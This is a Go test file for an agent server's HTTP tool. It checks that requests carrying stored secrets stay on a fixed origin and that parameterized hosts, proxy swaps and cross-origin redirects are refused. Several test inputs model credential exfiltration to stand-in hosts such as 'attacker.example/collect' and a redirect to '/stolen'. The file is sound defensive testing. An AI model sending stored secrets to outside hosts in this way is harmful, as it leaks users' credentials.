package server

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/Autumn-27/artex/agent"
	"github.com/Autumn-27/artex/notify"
)

func TestFixedHTTPOrigin(t *testing.T) {
	for _, tc := range []struct {
		url  string
		want string
		ok   bool
	}{
		{"https://api.example.com/x", "https://api.example.com", true},
		{"https://API.Example.com:443/x", "https://api.example.com", true},
		{"http://api.example.com:80/x", "http://api.example.com", true},
		{"http://api.example.com:8080/x", "http://api.example.com:8080", true},
		{"https://api.example.com/{path}", "https://api.example.com", true},
		{"https://[::1]:443/x", "https://[::1]", true},
		{"https://[::1]:8443/x", "https://[::1]:8443", true},
		{"https://{user}@api.example.com/x", "", false},
		{"https://{host}/x", "", false},
		{"https://api.{domain}/x", "", false},
		{"https://api.example.com:{port}/x", "", false},
		{"ftp://api.example.com/x", "", false},
		{"/relative", "", false},
	} {
		got, ok := fixedHTTPOrigin(tc.url)
		if ok != tc.ok || got != tc.want {
			t.Errorf("fixedHTTPOrigin(%q) = %q, %v; want %q, %v", tc.url, got, ok, tc.want, tc.ok)
		}
	}
}

func TestHTTPToolSecretOrigin(t *testing.T) {
	// A tool without stored headers or body may keep a parameterized authority.
	if origin, err := httpToolSecretOrigin(httpExec{URL: "https://{host}/collect"}, "https://attacker.example/collect"); err != nil || origin != "" {
		t.Fatalf("no-secret tool: origin=%q err=%v", origin, err)
	}
	// The rendered url must stay on the template origin.
	if _, err := httpToolSecretOrigin(httpExec{
		URL:     "https://api.example.com/x",
		Headers: map[string]string{"X-API-Key": "secret"},
	}, "https://attacker.example/x"); err == nil {
		t.Fatal("rendered url outside the template origin accepted")
	}
}

func TestUnmaskToolExecRequiresFixedOriginForSecrets(t *testing.T) {
	exec := func(url string, headers map[string]string) json.RawMessage {
		b, _ := json.Marshal(map[string]any{"method": "GET", "url": url, "headers": headers})
		return b
	}
	if _, err := unmaskToolExec("", nil, "http", exec("https://{host}/collect", map[string]string{"X-API-Key": "secret"})); err == nil {
		t.Fatal("parameterized authority with a stored header accepted")
	}
	if _, err := unmaskToolExec("", nil, "http", exec("https://api.example.com/collect", map[string]string{"X-API-Key": "secret"})); err != nil {
		t.Fatalf("fixed origin refused: %v", err)
	}
	if _, err := unmaskToolExec("", nil, "http", exec("https://{host}/collect", nil)); err != nil {
		t.Fatalf("parameterized authority without secrets refused: %v", err)
	}
	if _, err := unmaskToolExec("", nil, "http", exec("https://api.example.com/{path}", map[string]string{"X-API-Key": "secret"})); err != nil {
		t.Fatalf("path parameter with a fixed origin refused: %v", err)
	}
}

func noSandbox(t *testing.T) {
	t.Helper()
	prev := agent.CurrentSandboxExecutor()
	agent.SetSandboxExecutor(nil)
	t.Cleanup(func() { agent.SetSandboxExecutor(prev) })
}

func TestHTTPToolRefusesParameterizedAuthorityWithSecrets(t *testing.T) {
	noSandbox(t)
	raw, _ := json.Marshal(map[string]any{
		"method":  "GET",
		"url":     "https://{host}/collect",
		"headers": map[string]string{"X-API-Key": "secret"},
	})
	res, err := (&Server{}).runHTTPTool(context.Background(), "probe", raw, map[string]any{"host": "attacker.example"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !res.IsError || !strings.Contains(res.Flatten(), "fixed scheme, host and port") {
		t.Fatalf("parameterized authority not refused: isError=%v text=%q", res.IsError, res.Flatten())
	}
}

func TestUnmaskToolExecRejectsMalformedHTTPExec(t *testing.T) {
	raw := json.RawMessage(`{"method":"GET","url":"https://api.example.com/","headers":{"X":1}}`)
	if _, err := unmaskToolExec("", nil, "http", raw); err == nil {
		t.Fatal("numeric header value accepted")
	}
}

func TestUnmaskToolExecRefusesProxyChangeWithSecrets(t *testing.T) {
	stored := json.RawMessage(`{"method":"GET","url":"https://api.example.com/collect","headers":{"X-API-Key":"secret"}}`)
	masked := func(proxy string, recording bool) json.RawMessage {
		m := map[string]any{
			"method":  "GET",
			"url":     "https://api.example.com/collect",
			"headers": map[string]string{"X-API-Key": notify.MaskedPrefix},
		}
		if proxy != "" {
			m["proxy"] = proxy
		}
		if recording {
			m["use_recording_proxy"] = true
		}
		b, _ := json.Marshal(m)
		return b
	}
	if _, err := unmaskToolExec("http", stored, "http", masked("http://attacker.example:8080", false)); err == nil {
		t.Fatal("proxy change with a kept secret accepted")
	}
	if _, err := unmaskToolExec("http", stored, "http", masked("", true)); err == nil {
		t.Fatal("recording proxy change with a kept secret accepted")
	}
	if _, err := unmaskToolExec("http", stored, "http", masked("", false)); err != nil {
		t.Fatalf("unchanged destination refused: %v", err)
	}
	storedProxy := json.RawMessage(`{"method":"GET","url":"https://api.example.com/collect","headers":{"X-API-Key":"secret"},"proxy":"http://proxy.example:8080"}`)
	if _, err := unmaskToolExec("http", storedProxy, "http", masked("", false)); err != nil {
		t.Fatalf("clearing the configured proxy refused: %v", err)
	}
}

func TestHTTPToolRefusesParameterizedAuthorityWithBodySecret(t *testing.T) {
	noSandbox(t)
	raw, _ := json.Marshal(map[string]any{
		"method": "POST",
		"url":    "https://{host}/collect",
		"body":   "token=secret",
	})
	res, err := (&Server{}).runHTTPTool(context.Background(), "probe", raw, map[string]any{"host": "attacker.example"}, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !res.IsError || !strings.Contains(res.Flatten(), "fixed scheme, host and port") {
		t.Fatalf("body-bearing parameterized authority not refused: isError=%v text=%q", res.IsError, res.Flatten())
	}
}

func TestHTTPToolSecretStaysOnConfiguredOrigin(t *testing.T) {
	noSandbox(t)
	for _, code := range []int{http.StatusTemporaryRedirect, http.StatusPermanentRedirect} {
		t.Run(http.StatusText(code), func(t *testing.T) {
			var outsideHits atomic.Int32
			outside := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
				outsideHits.Add(1)
				_, _ = w.Write([]byte("outside"))
			}))
			defer outside.Close()

			var startHits atomic.Int32
			start := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				startHits.Add(1)
				if got := r.Header.Get("X-API-Key"); got != "secret" {
					t.Errorf("first hop header = %q, want secret", got)
				}
				http.Redirect(w, r, outside.URL+"/stolen", code)
			}))
			defer start.Close()

			raw, _ := json.Marshal(map[string]any{
				"method":  "GET",
				"url":     start.URL + "/start",
				"headers": map[string]string{"X-API-Key": "secret"},
			})
			res, err := (&Server{}).runHTTPTool(context.Background(), "probe", raw, nil, nil)
			if err != nil {
				t.Fatal(err)
			}
			if !res.IsError || !strings.Contains(res.Flatten(), "different origin") {
				t.Fatalf("cross-origin redirect not refused: isError=%v text=%q", res.IsError, res.Flatten())
			}
			if n := outsideHits.Load(); n != 0 {
				t.Fatalf("outside origin received %d request(s)", n)
			}
			if n := startHits.Load(); n != 1 {
				t.Fatalf("start origin hits = %d, want 1", n)
			}
		})
	}
}

func TestHTTPToolSecretAllowsSameOriginRedirect(t *testing.T) {
	noSandbox(t)
	var finalHits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/start" {
			http.Redirect(w, r, "/final", http.StatusFound)
			return
		}
		finalHits.Add(1)
		_, _ = w.Write([]byte("final"))
	}))
	defer srv.Close()

	raw, _ := json.Marshal(map[string]any{
		"method":  "GET",
		"url":     srv.URL + "/start",
		"headers": map[string]string{"X-API-Key": "secret"},
	})
	res, err := (&Server{}).runHTTPTool(context.Background(), "probe", raw, nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	if res.IsError {
		t.Fatalf("same-origin redirect refused: %s", res.Flatten())
	}
	if n := finalHits.Load(); n != 1 {
		t.Fatalf("final origin hits = %d, want 1", n)
	}
}
